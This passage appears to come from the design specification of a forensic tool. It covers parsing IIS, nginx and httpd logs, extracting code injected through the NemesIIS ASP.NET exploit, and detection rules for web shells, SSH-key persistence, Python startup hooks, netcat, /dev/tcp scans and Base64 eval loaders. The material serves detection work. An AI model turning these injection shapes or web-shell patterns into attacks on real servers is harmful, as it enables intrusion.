  (`HttpErrFieldRegex`, `content/exchange/artifacts/NemesIIS.yaml:322-325` of
  `Velocidex/velociraptor-docs` at `ca9e95f`). The first five lines that are not empty decide,
  as for a common log, and every line is then confirmed.
- A text that names its fields is read by them, as any W3C log is: `cs-uri` is the target
  whole, read where no `cs-uri-stem` is named, and `s-reason` the reason (`W3CFieldGroups`,
  `NemesIIS.yaml:296-320`). A `#Fields:` directive that names `s-reason` makes the log an error
  log, whose format is `httperr`.
- `Request.Reason` holds the reason. `Reasons.Refused` says, by `reasons.json`, that HTTP.sys
  answered a request itself, so that no application read it: a parse error, as `URL`,
  `BadRequest` or `Header`; a limit, as `URL_Length`; a service that is unavailable, as
  `AppOffline` or `QueueFull`; and a timer that ran out before a worker took the request, as
  `Timer_HeaderWait` or `Timer_AppPool` (`types-of-errors-logged-by-the-http-server-api.md:35-66`).
  A reason the table does not list is no refusal: `Connection_Abandoned_By_AppPool` is a
  request a worker process had when it quit (`:39`), `Connection_Dropped` one the client may
  have been answered (`:40`), and a reason no page names is not known.
- **Common and combined.** A request is `host - user [time] "request" status bytes`, and the
  combined format adds `"referer" "user agent"`; what follows them is left alone. The second field
  is `-`: nginx writes it so in its `combined` format
  (`src/http/modules/ngx_http_log_module.c:230-233` of `nginx/nginx` at `release-1.31.11`,
  `e9b917e`), and httpd writes `%l` as a dash unless `mod_ident` is present and `IdentityCheck` is
  on (`docs/manual/mod/mod_log_config.xml:140-144` of `apache/httpd` at `2.4.72`, `bb4b9b7`). A
  line with any other second field is no request, so a format that writes the virtual host before
  the client, such as the `vhost_combined` format or the Common Log Format with Virtual Host of
  httpd's manual (`:409`), is not read. The user is all that stands before the first ` [` that
  opens a valid time with a quotation mark behind it: a server escapes no space and no bracket in
  a user, and does escape a quotation mark, so a user that holds a time is read as a user. The time
  carries its zone and is given in UTC. A status is three digits or `-`.
- Inside a quoted field a backslash escapes the byte after it. httpd writes `\"`, `\\`, `\b`,
  `\n`, `\r`, `\t`, `\v` and `\x` with two hexadecimal digits; nginx writes `\x` and two digits
  for a quotation mark, a backslash and every byte that is a control or above 127. Each is read
  back to its byte, and any other escape stands as written.
- A request line is a method, a target and, where there is one, a protocol that begins `HTTP/`.
  A line of another shape, such as the bytes of a TLS handshake, has no method and stands whole
  as the path.
- `-` is an absent value, and httpd's `""` an empty user.

A text is a log only when all of it is: every line is a request, a directive of the W3C format
or empty. Any other text is read as the text it is, so an output that prints a few lines of a log
and then something else shows what it holds. `weblog.IsLog` and `weblog.Read` take the same
texts.

- The first lines refuse a text early, and every line is then confirmed. A W3C log opens, after
  any empty lines, with a run of directive lines whose first has the form `#Name:`, and that run
  holds a `#Fields:` directive naming `cs-method` or `cs-uri-stem`. A shebang, a comment of a
  script and a `#Fields:` line after prose open no log. A common or combined log is one whose
  first five lines that are not empty, or all of them where there are fewer, are each a request.
  A note that quotes a request beside prose, a script and a JSON file are no log.
- A directive is a line of the form `#Name:`, with a name of letters and hyphens. A line of a W3C
  log is a request when it has as many fields as the latest `#Fields:` names.
- A last line that no line break ends may be cut short, as the last line of a log copied while
  it was being written is. In the common and combined formats it holds no more than a request
  holds up to where it ends: a client of the bytes of an address or a host name, `-`, a user of
  one word, then the start of the time, of the request, of the status and of the bytes. In the
  W3C format it has fewer fields than `#Fields:` names, or it is `#` and the start of the name of
  a directive. Such a line is no request and is not read.
- The format of a common or combined log is that of its first request.

A request is decoded and kept on one line.

- The path and the query are split at the first `?` of the target, and the percent-escapes of
  each are decoded once. An escape that is not two hexadecimal digits stands as written.
- The query is decoded as a form is: `+` reads as a space, and `%2B` as `+`. In the path `+`
  stands, since a path holds `+` of its own.
- A control character, a line or paragraph separator such as U+2028, a format character and a
  byte that is no valid UTF-8 are then written back as percent-escapes of their bytes in the path
  and the query, and as `\x` and two hexadecimal digits in the client, the user, the user agent
  and the referer. No value of a request holds a line break, so none forges a line or a field.
- A backslash or a backtick that ends the target is written as its percent-escape, `%5C` or
  `%60`, wherever the target came from. bash and PowerShell continue a line that ends in either on
  the next, and so does `activity`, section 11: no line a request is written as continues on the
  next, so a request never joins the next and is never cited on another line or for another
  client.
- `Request.String` writes the time in RFC 3339 UTC, the client, the method, the status and the
  target, separated by one space, with `-` for an absent value. A request of the error log has
  its reason after the status, as `400:URL` and `-:Timer_ConnectionIdle`. The target is the path, then `?`
  and the query where there is one. It stands last with its white space as it is, so a command a
  parameter carries reads as it would in a script; white space in every other field is written
  as percent-escapes. The user agent and the referer are no part of the line.
- `Log.Text` is the log with each request written as its line and every other line empty, so a
  line of it has the number it has in the text. `Log.TextOf` is the same with the lines of the
  requests it leaves out empty. `Log.Lines` counts the lines as `inventory` does.

The evidence is hostile, and a log costs a bounded amount.

- A file over 64 MiB is noted `oversize` and its text is not kept, section 3, so a log over
  64 MiB is not read.
- A line over 256 KiB is no request, so a text that holds one is no log, unless the line is a
  directive of the W3C format. A server takes 8 KiB each of a target, a referer and a user agent by
  default and logs a byte of them as four, so no request makes a line of that length.
- A `#Fields:` directive that names more than 64 fields names none: a line after it is no
  request, so a text that holds one before the next `#Fields:` is no log.
- A text yields at most 1,000,000 requests. A log of 64 MiB holds more only where its lines
  average 67 bytes or fewer. The limit stays, because a crafted log of very short lines would
  otherwise cost without bound. `Log.Truncated` says that a log holds more and that those past the
  limit are not read, and `report` names each such log, and how many of its requests were read,
  as an error after its output is written, as it does a folder it skipped.
- The lines of a text are read one at a time and never split into a list, so a text of line
  breaks alone costs no more than its size.

### A log in the trace

slopMop follows what an agent framework leaves behind. A framework that runs on the attacker's own
infrastructure, as Cairn does, keeps its own files there: of its run an investigator holds the
files a worker wrote on the victim and the requests the victim's web server logged. A web-server
log is therefore read, by its requests. It is the one log of a host that rule 5 of `AGENTS.md`
lets a change add a reader for.

- `trace.IsWebLog` says that a file is read as a log: it is no script, and `weblog.IsLog`
  recognises all of its text. The trace reads the requests of every file that is no script and
  that `weblog.Read` takes, which are the same files. Such a file is not read as free text, as an
  audit log, as a structured report or for an encoded payload. The one thing it is decoded for
  is the code a request injects, as set out below.
- The text of a log is `Log.Text`: each request on the line it has in the file. Activities and
  known tools are found in it, so every line a finding quotes is the request as
  `Request.String` writes it, with the number of its line in the file. `Step.Log` names the
  format.
- A request whose user agent holds a text of `agents` in `tools.json` records that the tool ran
  against the server, as section 17 sets out. `Step.Sent` keeps the first 24 such requests of
  each tool.
- A client is shown when one of its requests carries the user agent of a known tool or shows an
  activity: `activity.ReadLines` gives every line that shows one, past the 12 a hit keeps. A
  request with no client shows only itself.
- A request of the error log that HTTP.sys refused shows only the activities of
  `activities.json` that are marked `refused`. No application read such a request: what its
  target holds was asked for and not done, so no command in it is read, and it uses no file.
  A pattern that names a bare status reads no line of the error log, whose status has a reason.
- A log is written by the server that answered. Behind a proxy that does not pass the client on,
  every request has the address of the proxy, so the requests of every client are those of one
  client: when one of them shows something, every request is read for indicators, and the misses
  of all count together, section 11.
- The text read for indicators is `Log.TextOf` the requests of the clients that are shown, and
  of each request that shows something itself: every request of such a client, on its line, as
  `Request.String` writes it. The requests of every other client are those of visitors, and are
  read for none, so the address of a visitor, what it asked for and what it says of itself are
  no indicator.
- The client of a request read so is an indicator of its line. The user agent of such a request is
  a `UserAgent` indicator, cut to 200 bytes as a line of evidence is, and is read for nothing else:
  what a client says of itself names no host of the intrusion, so the site a tool names in its own
  user agent is no indicator. `command` checks at load that `indicators.json` declares the type
  `UserAgent`.
- A log exposes nothing and names no target, as section 13 sets out.

### The time of a request

A web-server log is the one file whose lines the trace takes a time from: the time the server
writes on each request. It takes no time from its file. Every other file takes the time of the
file, and none of its lines has a time of its own.

- `Step.Time` is where a step stands. A log stands at the time of its first request, and at none
  where its requests give none; any other file stands at the time of the file. The steps are in
  that order, so `trace.json` has a log among the other files where its first request puts it.
- `Step.FileTime` is the time of the file for what a step shows that has no time of its own. A
  log has none: what a request of it does not date has no time.
- What the requests of a log show is dated by them. `Step.Showing`, `Step.Sending` and
  `Step.During` give the times of the first and the last request that show an activity, that
  carry the user agent of a known tool and that show a tactic. `Step.At` gives the time of the
  request on a line the step keeps as evidence, and `Sent.At` that of a request of a tool.
- An activity keeps its first 12 lines and, in `Hit.LastLine`, the number of its last. It is
  dated by the request on its first line and the request on its last.
- `Step.Held` gives when the requests that are read hold an indicator of `Step.Matches`. One
  that is the client or the user agent of requests has the times of the first and the last of
  them. One that stands in a target has the time of the first request that holds it, since an
  indicator is kept where it first stands.
- `command` dates a finding by these times: its `first` and `last`, and the `time` of each line
  of its evidence. The timeline places each activity and each known tool of a log at the times
  of its requests, where a file stands at the time of the file.
- A request with no time dates nothing, and the file of a log dates nothing either. A log with
  no `date` and no `time` field has no time.
- With a window of time, section 3, a log gives the requests whose own time is in it, both ends
  counted in. A request outside it, or with no time, is not read, and `Step.Unread` counts them.

### A request and the files it uses

A script is tied to the files it writes, by their names. A request is tied the same way to the
files among the evidence it uses: `trace` matches the file names a request uses, and names the
variables it sets that the file reads. `Step.Requests` holds, for a file, the requests that use
it, and `Step.Asks`, for a log, the files its requests use.

- The names a request uses are its path, and each word of a value of its query that is a path or
  a file name with an extension. A part of the query that sets no variable is a value by itself,
  and an address in a value gives the path after its host, up to a `?` or a `#`. A path the
  server answered 404 for names no file: the server did not find it. At most 16 names of a
  request are tried.
- A name names a file when it ends in the name of the file and the folders before agree as far
  as both go, whatever the case of their letters. `/pub/media/x.php` names
  `var/www/html/pub/media/x.php`, whose web root is not known, and `media/x.php`, read from below
  it; it does not name `srv/other/x.php`. A step upward, a drive and an empty part of a path
  name nothing.
- Where several files fit a name equally, the name does not say which, and it names none: a
  request for `/index.php` is tied to no file of a folder that holds several.
- A tie needs one of the two to show something. The request shows an activity; or the file shows
  an activity, a known tool or a watchlist match, holds injected code or is named by a command of
  injected code, or its path names an intent. So the request of
  a visitor for a file that shows nothing is no tie, and a request that shows something is tied
  to the page it was sent to, whatever that page shows. A log is marked by nothing of its own:
  what its requests show is theirs.
- `Request.Variables` names the variables the query of a request sets, each once: what stands
  before `=` in each part that `&` divides, up to the `[` of an array, 64 at most.
  `vars.Fields.Read` names the fields a file reads, by the patterns of `fields.json`. A tie names
  the variables that are both.
- Of PHP, `fields.json` reads `$_GET['name']` and `$_REQUEST['name']`, with or without quotes,
  and the form in braces. `$_GET` holds the variables of the query, whatever the method
  (`language/predefined/variables/get.xml:13-16` of `php/doc-en` at `e4aa219`), and `$_REQUEST`
  holds by default those of `$_GET`, `$_POST` and `$_COOKIE` (`request.xml:13-16`). `$_POST` holds
  the variables of the body (`post.xml:13-15`), which a log does not record, so a field read
  from the body or from a cookie is never named.
- A file counts every request that uses it, has the times of the first and the last, and keeps
  the earliest 24, by the time of the request, then by the log and the line. A request with no
  time is counted and gives no time.
- A tie changes nothing else. The client of a request is no indicator for using a file, a file
  gains no tactic from the requests that use it, and an intent identifier in a target is not
  read: a request belongs to an intent through the file it uses.
- A name that differs from the name of a file by its extension names nothing, so a request for
  `/reports/x` is not tied to `reports/x.php`.

### The code a request injects

The exploit of CVE-2026-142748 (NemesIIS) has a server compile code that a request carries in
its path, and run it as the account of the application pool. What an investigator holds of it is
the request in the IIS log, and what the compilation left under `Temporary ASP.NET Files`: the
generated source, the preservation file and the assembly. None is the record of a sensor: the
log is a web-server log, and the files are what the request had the server write. `injection`
reads the code from each, `trace` reads the commands the code starts as those of a script, and
ties a request to the files that hold the same code.

- A text injects code where it holds a line break, U+2028 or U+2029 in one of the ways
  `injections.json` lists, and the opening of a form with a line break after it. The opening of
  the form `NemesIIS` is what ends the name ASP.NET writes into a line directive: a quotation
  mark, a comma, a whole number as Visual Basic writes one, and a closing bracket
  (`ExternalSourceGroup`, `spec/preprocessing-directives.md:210-212` of `dotnet/vblang` at
  `0712f0b`). What stands before it in the path is not read: a colon, padding, or a token that
  changes from one request to the next. A text with no line break, or with no opening, is read
  for none, so a class of Visual Basic that has a shared constructor is no injection.
  `docs/research/nemesiis/injected-code.md` gives where each part of the shape comes from.
- The code is the lines after the opening, up to the line that takes up the rest of the path:
  one that begins with a comment mark or with `#ExternalSource`. The lines of `scaffold` are
  left out, since they hold the code in place and do nothing of their own: `#If`, `#Const`,
  `#EndIf`, `End Sub`, `Shared Sub New`, the `Sub` that takes `__ctrl`, and
  `#End ExternalSource`. A line is cut into its statements at each `:` outside a string literal
  and outside brackets. The statements stand one after another, `; ` between two, cut to
  4 KiB. A code that is cut ends in its size and its SHA-256, so two that begin alike are two.
- The code is read readable, as `Readable` of the artifact `Windows.Detection.NemesIIS` writes
  it (`content/exchange/artifacts/NemesIIS.yaml:1252-1260` of `Velocidex/velociraptor-docs` at
  `ca9e95f`): a line break as `; `, a curly or a full-width quotation mark and each of their
  encoded forms as `"`, a curly apostrophe as `'`, `%20` as a space, `%23` as `#` and `%26` as
  `&`. The server writes a space of a path as `+` in a W3C log, so `+` reads as a space in the
  path of such a log; a `+` the code itself holds reads as a space there too.
- Each slash of the code is read as a backslash. ASP.NET writes into the directive the path as
  it stands on disk (`System.Web/Compilation/BaseCodeDomTreeGenerator.cs:894` of
  `microsoft/referencesource` at `ec9fa9a`), so what the server compiles holds a backslash for
  each slash of the request, and code holds no other slash: the slash of `cmd /c` is written
  as `Chr(47)`, or comes with the request.
- The page is what follows `Windows/WinSxS/` in the rest of the path: the folder of the
  component and the page in it, which the request has the server compile. A scanner tries one
  folder after another, so one code names several pages.
- A command the code starts is read by the `starts` of `injections.json`: the program and the
  arguments handed to `Process.Start` or `ProcessStartInfo`, set as `FileName` and `Arguments`,
  handed to `Shell`, or handed to `Run` or `Exec` where the code holds `WScript.Shell`. What is
  handed is read as far as the code writes it: a string literal, a quotation mark written twice
  read as one; a character by its number, `Chr` or `ChrW`; a name an earlier statement gives a
  value; and those joined by `&` or `+`. A part the code takes from the request stands in the
  command as `{header:X-Cmd}`, and a part it works out some other way as `{?}`.
- Where the code does not write the program, the line is no command: `Injection.Fed` says
  where it comes from, as `header X-Cmd`, or holds the expression as the code writes it, cut to
  96 bytes. A call that is handed a name alone, or an object it makes on the spot, gives
  neither: the program is set on the object. `takes` reads each field of the request the code reads: a header, a cookie, a
  server variable, a field of the form or of the query, the user agent, or the body. What a
  request sent in one is in no log, since a W3C log records neither a header nor a body. A code
  yields at most 32 commands of 2 KiB each; a value is followed through 8 names or brackets,
  and a code through 1 MiB of expressions.
- A request that injects code is written with its path and its query readable, so its line reads
  as a line of a script does: `Request.String` writes `/:",1); #If P=0; End Sub; Shared Sub
  New; ...`. Every activity is read on it as it stands, `Process.Start(` as `ProcessStart` and
  `s_autogenKeys` as `MachineKeyRead`, and the indicators of the line are those of the readable
  text. The line keeps each slash as the log holds it.
- Each command is parsed as section 7 sets out. Its tools join those of the log, each first
  command stands on the line of its request, and the tactics of a tool are dated by the requests
  that carry the code: `Step.Running` gives the first and the last. An encoded command is decoded
  as section 9 describes, and the commands it holds join the lines.
- `Step.Injections` holds each code of a log once, in the order of its first request: its form,
  the code, its commands, where a command line it does not write comes from, the fields it
  reads, the tools, the pages, the clients and the
  statuses the server answered with, the count of the requests that carry it with the earliest
  24, the files that hold it and the files its commands write. A log keeps 4,096 different codes;
  `Step.Dropped` counts the requests that carry another, and `report` names the log as an error
  after its output is written.
- A request of the error log that HTTP.sys refused carries code the server never read. Its
  code is listed with the others and counted, in `Injection.Refused` with the reasons in
  `Injection.Reasons`, and it stands as the log holds it: its commands are no tools of the log,
  date no tactic and tie no file. The commands of a code are those of the log from its first
  request that was not refused. A request with any other reason of the error log, as one a
  worker process abandoned, is read as a request the server read.
- The status of a request does not say whether its code ran. Huntress reports 500 and 200 for
  requests that compiled on one server, and that a request the server rejects, as with 404,
  compiles nothing; the artifact reads 888 as the status a scanner's own code sets (`:51`). The
  code runs before the error the request ends with, so the code can set the status itself. A
  finding therefore lists every status, and what shows that a code reached the compiler is a
  file that holds it.

A file that is no log and no script is read for the code it holds.

- ASP.NET writes the path of a page into what it compiles. The generated source holds it in a
  line pragma, `#ExternalSource("<path>",<line>)`, which `VBCodeGenerator` writes without
  escaping (`System/compmod/microsoft/visualbasic/VBCodeProvider.cs:1694-1701` of
  `microsoft/referencesource` at `ec9fa9a`). The preservation file holds it as `virtualPath` and
  in each `filedep`. The assembly holds it as a user string, since the constructor of the page
  sets `AppRelativeVirtualPath` to it (`System.Web/Compilation/TemplateControlCodeDomTreeGenerator.cs:62-75`).
  The assembly of one page is named `App_Web_`, a name made from the path of the page and a
  random token (`BuildManager.cs:46-49,1699-1702`), the source that name, a number and the
  extension of the language (`AssemblyBuilder.cs:408-417`), and the preservation file ends
  `.compiled` (`BuildResultCache.cs:387`).
- A line of a text that holds code is read with the code readable, in place, so it keeps its
  number. A line that quotes a request as a W3C log writes it, with `+` for each space, is read
  so where the lines of its code hold a `+` and no space. A binary is read by
  `evidence.File.Strings`, section 3: the
  marks of the form are `)` and a line separator, which the user string of a compiled page holds
  after the opening (`$sc1` of the rule `EXPL_NemesIIS_CVE_2026_142748_VB_Injection_Dec26`,
  `NemesIIS.yaml:645`). The readable strings are its text, with no line of the file.
- `Step.Holds` holds each code of a file once, 16 at most. The commands of the code join the
  tools of the file and its tactics follow, at the time of the file: a compiled page shows what
  its code starts where no log holds the request.
- A request that injects code uses, beside the file its path names, each file that holds the
  same code and each file the code names: a word of a command line or of a string literal that
  is a path or a file name with an extension, fitted to a file as a name of a request is. The
  file a redirection writes, `> C:\Windows\TEMP\o_k3x9qa.txt`, is so tied to the request that
  wrote it, and is one of `Step.Outputs` of the log; the request whose code reads that file
  into its response is tied to it too.
- A file that holds code, and a file injected code names, shows something by itself: a request
  for it is tied to it, as the request that reads an output back is.
- `command` lists each code once as a finding of the kind `injected`, whichever logs and files
  hold it. Its tactics and techniques are those of the tools it starts and of the activities
  its text shows, and it is `medium` at least. Code that HTTP.sys refused each time, and that
  no file holds, started nothing: it has no tactic and no technique, and is `low`.

## 11. Activities

A tactic table names the command that ran. `curl`, `Invoke-RestMethod` and `az` say nothing about
what a call does, so `activity.Read` reads the text of every file, script or output, and names
the operations it shows.

- An activity is found where one of its patterns matches a line. A command continued over lines
  with a bash backslash or a PowerShell backtick is one line. No request of a log ends in either,
  section 10.
- A script often keeps a host in one variable and builds each address from it. An activity can
  therefore declare `paths`: patterns that count only in a text that matches the activity's
  `context` somewhere, such as the Microsoft Graph host. Graph resource names in a path are matched
  in their documented case, so `/Users/bob` is not `/users`.
- An activity can declare `file` instead of a context: an expression that the path of the file,
  slash separated, must match for its `paths` to count. `activity.ReadFile` and `ReadLines`
  take the path, and `trace` hands `ReadLines` the path of each file; `Read` takes none, and
  such paths count in no text it reads. A path counted so is tried only in the files the
  expression names, so it may have no literal.
- `unless` drops a line: a read is not counted as a write, and the most specific activity wins.
- A record of connections is read together. An activity can declare a `spread`: patterns with a
  group `to`, what a line reaches, and a group `at`, where. Their lines count once the text
  reaches one `to` at `least` places. A pattern may have a third group, `in`, a window of time:
  then the lines count once one `to` is reached at `least` places within one `in`.
  `NetworkServiceDiscovery` reads so the lines of `tcpdump`,
  netfilter, Sysmon event 3, auditd, Zeek, the Windows firewall, netflow and `strace`: a host
  reached at ten ports or more is a scan, and a host reached at one port, however often, is
  not. A pattern keeps at most 200,000 lines of a text. An activity can be a spread alone.
- A pattern is tried only on the lines that hold a literal every match of it must hold, as
  section 4 describes. A test fails when a pattern has none, unless it counts only in a file
  of a given name.
- A step's tactics are those of its tools plus those of its activities.
- The report counts, for each activity, the lines that show it. A loop counts once: the tool
  does not run the script.
- An activity keeps the first 12 lines of each file that show it, each with its line number in the
  file and cut to 200 bytes. A command continued over lines is quoted joined, under the number of
  its first line.
- A subject is what a line acts on: a pattern with one group, tried on a line the activity
  matched, captures it and its label says what it is. `useradd -m svc` gives `account svc`, and
  `echo "$KEY" >> ~/.ssh/authorized_keys` gives `file ~/.ssh/authorized_keys`.
- A subject that is one variable is given the value the script sets it to, and keeps the name:
  `/tmp/tool ($F)`. `vars.Read` takes `NAME=value`, `export NAME=value`, `set NAME=value` and
  `$NAME = value`, the last assignment of a name, and the default of `${NAME:-default}`. A value
  that is computed is not read, and a variable that is never set is no subject.
- A name has a tactic in `tactics.json` only when the name alone says what the command does.
  `certutil`, `bitsadmin`, `reg`, `chmod`, `crontab`, `history`, `tar`, `Invoke-WebRequest`,
  `Invoke-RestMethod` and the Python `requests` calls have none: the activity found on the
  line gives one. A name the detection analytics of ATT&CK give a technique by itself has the
  tactic of that technique: `curl` and `wget` are of Discovery as `T1016.001`, and `systemctl`
  as `T1518.002`, whatever else the line shows.
- A scanner of the web is of Reconnaissance by its name. ATT&CK names `dirb` and `gobuster` as
  tools of Wordlist Scanning, `T1595.003`, and `ffuf`, `feroxbuster`, `wfuzz`, `dirsearch` and
  `kiterunner`, which ask a server for the paths of a wordlist, are filed there too. `nikto`,
  `nuclei`, `wpscan` and `dalfox`, which look for weaknesses a server has, are Vulnerability
  Scanning, `T1595.002`. `whatweb`, `httpx` and `katana` are of Discovery, and `sqlmap` of
  Execution.
- A write to a path is read from the command that makes it: a redirection, `tee`, `cp`, `mv`,
  `install` or `sed -i`. Reading the same path is a different activity or none.
- A share is an activity by what a command does with it. `net view \\host`, `net share`,
  `Get-SmbShare`, `smbclient -L`, `smbmap`, `--shares`, `showmount -e` and the like list the
  shares of a host. `net use`, `New-PSDrive`, `New-SmbMapping`, `pushd`, `mount` and
  `smbclient` open one. `net use /delete` and `Remove-SmbMapping` close one.
- A copy is read by where the share stands: `copy`, `xcopy`, `robocopy`, `move` and
  `Copy-Item` from a share collect what it holds, and to a share they carry a file to another
  system, as `get` and `put` of `smbclient` do. A copy between two shares collects. A copy on
  one machine is no activity, and neither is a share that is made, `net share name=path`.
- What a system, its network and its cloud are is learnt by the commands ATT&CK files under
  Discovery, and the two tables share them as the detection analytics of ATT&CK name them. A
  command the analytics name alone is filed in `tactics.json` under every technique they give
  it: `whoami` is `T1033`, `ping` `T1016.001` and `T1018`, `id` `T1033`, `T1069`, `T1069.001`
  and `T1087.001`, `cat` `T1654`, and `ls` `T1083` and `T1518.002`. Every use of the command
  shows them. What a flag, a subcommand or a path tells apart is an activity: `net user` lists
  the accounts of a system and `net user /domain` those of a domain, and `esxcli`, `aws`, `az`,
  `gcloud`, `docker` and `kubectl` are read by their subcommand.
- A command with a flag that the analytics file under several techniques shows each of them:
  `cat /etc/passwd` is `T1033`, `T1087` and `T1087.001`, `sc query` `T1007`, `T1518.001` and
  `T1518.002`, and `systemsetup -gettimezone` `T1124`, `T1614` and `T1614.001`. `GroupEnumeration`
  and `AccountEnumeration` are the techniques `T1069` and `T1087` themselves, beside their parts.
- A command stands in two tactics where the analytics give it a technique of another:
  `netcat` is a tool of Exfiltration and `T1046` of Discovery, and `powershell` is `T1059.001`
  of Execution and `T1217` of Discovery.
- A function or a library the analytics name alone is an activity where a file names it:
  `IsDebuggerPresent`, `NtQueryInformationProcess`, `EnumWindows`, `Sleep(`, `WaitForSingleObject`
  and `pcap_open_live`, and an operation of a cloud by the name its interface gives it,
  `DescribeInstances` or `describe_instances`.
- Where the analytics name what a sensor records and no tool, the activity is the function, the
  class, the key or the address a script or a log holds: `NetUserEnum` and `DirectorySearcher`
  for accounts, `GetNativeSystemInfo` for the system, `Win32_Keyboard` and the key `USBSTOR` for
  devices, `GetLastInputInfo` and the key `RecentDocs` for a person at the system. An operation
  of AWS that many programs name too, `ListUsers` or `ListGroups`, counts as CloudTrail writes
  it, as `iam.list_users(` or as `iam:ListUsers`.
- A macro of Office lists accounts through the objects it asks: `GetObject("WinNT://")`,
  `ADSystemInfo`, `WScript.Network`, `Application.UserName` and `Environ("USERNAME")`.
- `$USER` and `$LOGNAME` show who is signed in where a line prints one, keeps it or tests it.
  As an argument of another command, `-u "$USER"`, either shows nothing.
- A scan is an activity as its command runs it, as a script writes it, a loop over ports with
  `connect_ex`, `TcpClient` over a range or `/dev/tcp/$host/$port`, as a scanner answers,
  `Nmap scan report for` and `22/tcp open`, and as a sensor names it, `ET SCAN`.
- A wait is `T1497.003` by any name: `sleep`, `Start-Sleep`, `Sleep(`, `nanosleep`,
  `WScript.Sleep`, `timeout /t`, `ping -n` and `ping -c N -i N`.
- A subcommand of `net` is read with what it may be given, to the end of the command.
  `net accounts` and `net accounts /domain` show the password policy; `net accounts /minpwlen:0`
  sets it and shows no activity, and neither does the line of a help text that sets out the
  syntax.
- A file is read by the command that reads it: `cat`, `less`, `more`, `head`, `tail`, `cut` and
  `sort` before their options and paths, and `grep` and `awk` anywhere before the path.
  `/etc/passwd` gives the accounts of a system, `/etc/group` its groups, `/etc/hosts` the other
  systems, `/etc/os-release` what the system is, `/etc/login.defs` the password policy and a
  file of `/var/log` its logs. A sentence that names the path shows nothing.
- A command of a network device, `show version` or `show ip route`, is read where it begins a
  line, stands in quotes or follows a prompt.
- Security software and backup software are an activity where a command that lists processes,
  services, packages or paths names a product: `tasklist | findstr MsMpEng`,
  `systemctl status falcon-sensor`, `sc query VeeamBackupSvc`. The command stands where a
  command begins, and one that stops the product is no such activity.
- The commands the analytics give with a flag show the technique without a product: `sc query`,
  `ps aux`, `ps -e`, `systemctl status` and a read of `/etc/init.d` are
  `SecuritySoftwareDiscovery`, and `sc query`, `reg query`, `ps aux` and `find` under `/etc`,
  `/opt` or `/var` `BackupSoftwareDiscovery`. Backup software is also the word `backup` beside
  a command that lists, a file of its settings, and `wbadmin get`, `vssadmin list` and
  `tmutil listbackups`.
- A check for a virtual machine is an activity where the line says what it looks for: a file
  of `/sys/class/dmi/id`, `systemd-detect-virt`, `system_profiler SPHardwareDataType`,
  `ioreg -l`, or a maker of virtual machines beside `dmesg`, `systeminfo` and the like.
  `dmidecode`, `lspci`, `lscpu` and `kextstat` are `T1497.001` by their names. It is also what
  a guest of a hypervisor leaves: a key, a driver, a service, a process or a library of its
  tools, `VBoxGuest` or `vmtoolsd.exe`, the first bytes of the address of a network card,
  `00:0C:29`, and a class or a function that gives the number of processors or the size of
  memory. The activity shows `T1497.001` and `T1497`.
- A reachable Internet is an activity where `ping`, `tracert`, `Test-NetConnection`, `curl` or
  `wget` goes to a public resolver, a large site or an address made for the test. Against any
  other host the command shows its technique by its name and no activity.
- The console of a cloud is an activity where a file names its address: the portals of Azure,
  Entra ID and Microsoft 365, the consoles of AWS and Google Cloud, and the admin pages of
  Google Workspace, Okta, Salesforce, Slack and Zoom. A log shows it by the sign-in it records:
  `ConsoleLogin` of CloudTrail, the application `Azure Portal` of Entra ID and
  `user.session.access_admin_app` of Okta.
- The services of a cloud are an activity at the address each is asked at: Azure Resource
  Manager, Microsoft Graph, the Okta API, the Admin SDK of Google Workspace and the Zoom API.
  A request that writes shows none. Salesforce and Slack answer a question however it is sent,
  so `HostedServiceDiscovery` reads the question: the objects and the tooling interface of
  Salesforce, `team.info` and `conversations.list` of Slack. `chat.postMessage` is no question.
- A web shell is a script of a server that takes what it does from the request. `WebShellUpload`
  is `move_uploaded_file` handed a field of `$_FILES` and a destination the request chooses: one
  that holds a field of `$_GET`, `$_POST`, `$_REQUEST` or `$_COOKIE`, as `$_POST['p']` does, or
  the name the client gave, `$_FILES[...]`, joined on as it stands after the comma or a dot, as
  in `"./" . $_FILES['f']['name']`. A name passed through a function,
  `$dir . '/' . basename($_FILES['f']['name'])`, is the form of an honest upload and shows
  nothing, and neither does a destination with no field of the request in it.
- `WebShellCommand` is `system`, `exec`, `shell_exec`, `passthru`, `popen`, `proc_open`, `eval` or
  `assert` handed a field of the request or a header, `$_SERVER['HTTP_...']` or `getallheaders()`,
  and the backticks of PHP around a field of the request. PHP runs what backticks hold as a
  command and reads a field in them as it does in double quotes
  (`Zend/zend_language_parser.y:1320,1420-1425` of `php/php-src` at `php-8.4.19`, `d4242a6`):
  with its key unquoted, `$_GET[c]`, or in braces, `{$_GET['c']}` and `${_GET['c']}`
  (`:1619-1646`). A quoted key outside braces is a parse error
  (`Zend/zend_language_scanner.l:2349-2375`), so a field written so is no PHP. The backticks count
  where they stand as an expression, with the closing backtick: after `=`, `<?php`, `echo`,
  `print`, `return`, an opening bracket or a semicolon, or opening a line as a statement that `;`
  or `?>` ends. A field in backticks in prose, as Markdown quotes `$_GET['page']`, shows nothing.
  A call through an object, `$db->exec(`, an argument passed through `escapeshellarg` and a line
  of a comment show neither. The field is the subject `command`, the function the subject
  `function`; the field of an upload is `file`, its whole destination `saved as`.
- `WebShellPolyglot` is the open tag `<?php` in a text a line of which opens with the signature
  of an image, `GIF87a`, `GIF89a`, `GIF8;` or the signature of PNG, whose first byte reads as
  U+FFFD. Only a file whose text is read shows it: an image with a NUL in its first 4,096 bytes,
  as a whole PNG or JPEG has, is a binary, and its text is not searched.
- `PythonStartupHook` is a line that begins `import` or `from <module> import`, each word
  followed by a space or a tab, in a file named `sitecustomize.py` or `usercustomize.py`, which
  `site.py` of Python runs at start; and a command or an `open` for writing that makes
  `sitecustomize.py`, `usercustomize.py` or a `.pth` file under `site-packages` or
  `dist-packages`. The module is the subject `module`, the file `file`. A `.pth` file is not read
  by itself: the packages of an environment of Python ship `.pth` files whose line begins
  `import` as a hook's does, so its text does not tell a hook from an honest file.
- `CronTableEntry` is a line of a crontab with five fields of time and date, or a nickname such
  as `@reboot`, then a command, in the crontab of an account: a file under `var/spool/cron/` or
  `var/spool/cron/crontabs/`. What follows the schedule is the subject `runs`. The files of
  `etc/cron.d/` and `etc/crontab` hold the schedule a system ships with and show nothing by
  themselves; a command that writes one is `ScheduledJobCreation`. The same line in any other
  file, a listing of `crontab -l`, shows nothing.
- `EncodedScriptLoader` is `new Function`, `Function` or `eval` handed what `atob` decodes from
  a quoted Base64 literal or a name. A literal is decoded as section 9 describes, so the activities
  and indicators of the code it carries are found too.
